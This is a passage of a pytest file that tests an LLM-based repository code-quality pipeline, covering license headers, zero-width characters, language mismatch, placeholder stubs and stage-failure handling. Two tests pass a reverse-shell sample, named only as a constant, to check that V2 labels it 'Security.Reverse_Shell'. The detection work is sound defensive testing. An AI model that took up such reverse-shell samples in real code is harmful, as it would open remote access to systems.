    assert input_content_findings(zero_width) == []

    apache = repository_data(APACHE_HEADER + "package x;\n", language="java", file_name="A.java")
    assert license_findings(apache)
    assert LLMRepositoryCodeQualityPipeline.eval.__func__ is not LLMRepositoryCodeQualityPipelineV2.eval.__func__


def test_v1_pipeline_emits_no_v2_labels(monkeypatch):
    called = []

    def fake_stage(cls, evaluator, input_data, config):
        called.append(evaluator.__name__)
        return reviewed(evaluator)

    _disable_repository_scanners(monkeypatch, LLMRepositoryCodeQualityPipeline)
    monkeypatch.setattr(LLMRepositoryCodeQualityPipeline, "_run_stage", classmethod(fake_stage))
    data = repository_data(APACHE_HEADER + REVERSE_SHELL_SCRIPT, language="sh", file_name="run.sh")
    result = LLMRepositoryCodeQualityPipeline.eval(data)
    assert called == [
        "LLMTextAdvertisement", "LLMRepositorySecurityProhibition", "LLMRepositorySecurityPolitics",
        "LLMRepositoryCandidateReview",
    ]
    assert not V2_ONLY_LABELS & set(result.label)
    assert result.applicable


def test_v2_pipeline_flags_what_v1_ignores(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryLicenseReview:
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Security.License_Header"], reason=["Apache boilerplate header"],
            )
        if evaluator is LLMRepositoryReverseShellReview:
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Security.Reverse_Shell"], reason=["shell bound to a remote socket"],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    data = repository_data(APACHE_HEADER + REVERSE_SHELL_SCRIPT, language="sh", file_name="run.sh")
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert result.metric == "LLMRepositoryCodeQualityPipelineV2"
    assert {"Security.License_Header", "Security.Reverse_Shell"} <= set(result.label)


def test_v2_hard_gates_contextual_characters_before_any_stage(monkeypatch):
    called = []

    def fake_stage(cls, evaluator, input_data, config):
        called.append(evaluator.__name__)
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    data = repository_data(
        "value = 'a\u200bb'  # zero width\nprint('hello world')\n", language="python", file_name="main.py"
    )
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert called == []
    assert result.label == ["Effectiveness.Contextual_Character_Anomaly"]
    assert result.score == 0


ABSTRACT_STUB = "class BaseWorker:\n    def process(self, item):\n        raise NotImplementedError\n"
# Long enough to clear the minimum-length hard gate, so only the language verdict shows.
DOCUMENT_CONTAINER_CONTENT = "prose only content that clears the minimum length gate for this record\n"


def test_pipeline_confirms_language_mismatch_through_the_model(monkeypatch):
    seen = {}

    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryLanguageReview:
            seen["candidates"] = getattr(input_data, "repository_language_candidates")
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Effectiveness.Language_Content_Mismatch"],
                reason=["the record is prose in a document container, not Python"],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    result = LLMRepositoryCodeQualityPipelineV2.eval(
        repository_data(DOCUMENT_CONTAINER_CONTENT, language="python", file_name="notes.md")
    )
    assert seen["candidates"][0]["declared_language"] == "python"
    assert "Effectiveness.Language_Content_Mismatch" in result.label
    reason = result.reason[result.label.index("Effectiveness.Language_Content_Mismatch")]
    assert "declared language 'python'" in reason


def test_pipeline_drops_language_candidate_the_model_rejects(monkeypatch):
    monkeypatch.setattr(
        LLMRepositoryCodeQualityPipelineV2, "_run_stage",
        classmethod(lambda cls, evaluator, input_data, config: reviewed(evaluator)),
    )
    result = LLMRepositoryCodeQualityPipelineV2.eval(
        repository_data(DOCUMENT_CONTAINER_CONTENT, language="python", file_name="notes.md")
    )
    assert "Effectiveness.Language_Content_Mismatch" not in result.label
    assert result.label == ["QUALITY_GOOD"]


def test_pipeline_maps_confirmed_placeholder_to_the_rule_label(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryPlaceholderReview:
            return EvalDetail(
                metric=evaluator.__name__, status=True, score=0,
                label=["Effectiveness.Placeholder_Implementation"],
                reason=["concrete class ships an unfinished override"],
            )
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    result = LLMRepositoryCodeQualityPipelineV2.eval(repository_data(ABSTRACT_STUB, file_name="worker.py"))
    # The interim stage label never reaches the report; the rule owns the taxonomy.
    assert result.label == ["Effectiveness.NotImplemented_Placeholder"]
    assert "class=BaseWorker" in result.reason[0]


def test_pipeline_drops_placeholder_the_model_explains_by_contract(monkeypatch):
    monkeypatch.setattr(
        LLMRepositoryCodeQualityPipelineV2, "_run_stage",
        classmethod(lambda cls, evaluator, input_data, config: reviewed(evaluator)),
    )
    result = LLMRepositoryCodeQualityPipelineV2.eval(repository_data(ABSTRACT_STUB, file_name="worker.py"))
    assert result.label == ["QUALITY_GOOD"]


def test_grant_only_license_candidate_does_not_fail_open(monkeypatch):
    def fake_stage(cls, evaluator, input_data, config):
        if evaluator is LLMRepositoryLicenseReview:
            return execution_error(evaluator.__name__, "ConvertJsonError")
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    data = repository_data(
        "// This file is released under the MIT license.\nint main() { return 0; }\n",
        language="cpp", file_name="main.cpp",
    )
    assert license_candidates(data)[0]["family_matched"] is False
    result = LLMRepositoryCodeQualityPipelineV2.eval(data)
    assert "Security.License_Header" not in result.label
    assert "REVIEW_EXECUTION_ERROR.license" in result.label
    assert result.applicable is False


def test_ambiguous_stage_failure_reports_no_confirmed_label(monkeypatch):
    ambiguous = (
        LLMRepositoryFormatCharacterReview,
        LLMRepositoryLanguageReview,
        LLMRepositoryPlaceholderReview,
    )

    def fake_stage(cls, evaluator, input_data, config):
        if evaluator in ambiguous:
            return execution_error(evaluator.__name__, "ConvertJsonError")
        return reviewed(evaluator)

    monkeypatch.setattr(LLMRepositoryCodeQualityPipelineV2, "_run_stage", classmethod(fake_stage))
    result = LLMRepositoryCodeQualityPipelineV2.eval(
        repository_data(AMBIGUOUS_FORMAT_CONTENT, language="cpp", file_name="main.cpp")
    )
    assert "REVIEW_EXECUTION_ERROR.format_character" in result.label
    assert "Effectiveness.Contextual_Character_Anomaly" not in result.label
    assert result.applicable is False
    assert result.score is None


def test_v2_sources_define_no_report_only_labels():
    """No suspected tier survives: ambiguous verdicts are model-adjudicated or silent."""
    from dingo.model.llm.repository_code_quality import common

    package_root = Path(common.__file__).resolve().parent.parent
    offenders = [
        f"{path.name}:{number}"
        for path in sorted(package_root.rglob("*.py"))
        for number, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1)
        if "_Suspected" in line or re.search(r'"[A-Za-z]+\.[A-Za-z_]+_Review"', line)
    ]
    assert offenders == []
